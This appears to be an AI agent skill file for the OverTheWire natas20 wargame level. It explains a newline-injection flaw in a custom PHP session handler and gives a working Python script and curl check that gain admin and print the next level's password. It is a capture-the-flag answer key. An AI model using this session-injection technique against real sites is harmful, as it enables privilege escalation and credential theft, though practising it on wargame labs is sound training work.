---
name: natas-20
description: >-
  Use when solving OverTheWire natas20: given natas20 credentials, exploit the
  custom session save handler's newline injection by setting name to "x\nadmin 1"
  to write an admin=1 session line, then re-read to dump natas21's password, and
  print it.
---
# natas20

Solve OverTheWire **natas20** and print **natas21's** password.

## Weakness

The level installs a custom session save handler. `mywrite()` serializes the
session as one `key value` line per entry, and `myread()` parses the file back by
splitting on newlines into `key => value`. The `name` value is stored verbatim,
so embedding a newline in `name` injects an extra session line. Setting
`name = "x\nadmin 1"` writes:

```
name x
admin 1
```

On the next read `$_SESSION["admin"] == "1"`, and `print_credentials()` dumps
natas21's password.

## Approach

Using a single chosen alnum `PHPSESSID` cookie:
1. POST `name=x\nadmin 1` (newline URL-encoded as `%0a`) to write the injected
   session file.
2. Request the page again with the same cookie; `myread()` sets `admin=1` and the
   page prints the `Password: <pw>` line.

## Run

Inputs: natas20 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there.

```bash
python3 solve.py <natas20_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, urllib.parse, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas20_password>")
BASE = 'http://natas20.natas.labs.overthewire.org/index.php'
AUTH = base64.b64encode(f'natas20:{PW}'.encode()).decode()
SID  = 'pwnsess1'                         # any alnum/dash session id we choose

def req(data=None):
    r = urllib.request.Request(BASE, data=data)
    r.add_header('Authorization', 'Basic ' + AUTH)
    r.add_header('Cookie', f'PHPSESSID={SID}')
    for _ in range(4):                    # retry transient drops (IPS on path)
        try:
            return urllib.request.urlopen(r, timeout=15).read().decode(errors='replace')
        except Exception:
            pass
    return ''

# 1) inject the extra "admin 1" line into the session file
req(urllib.parse.urlencode({'name': 'x\nadmin 1'}).encode())
# 2) re-read the session; admin is now 1
body = req()
m = re.search(r'Password:\s*([^\s<]+)', body)
print(m.group(1) if m else 'NOT FOUND')
```

## Verify

Confirm the recovered password authenticates to natas21 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas21:<printed_password>" \
  http://natas21.natas.labs.overthewire.org/
```
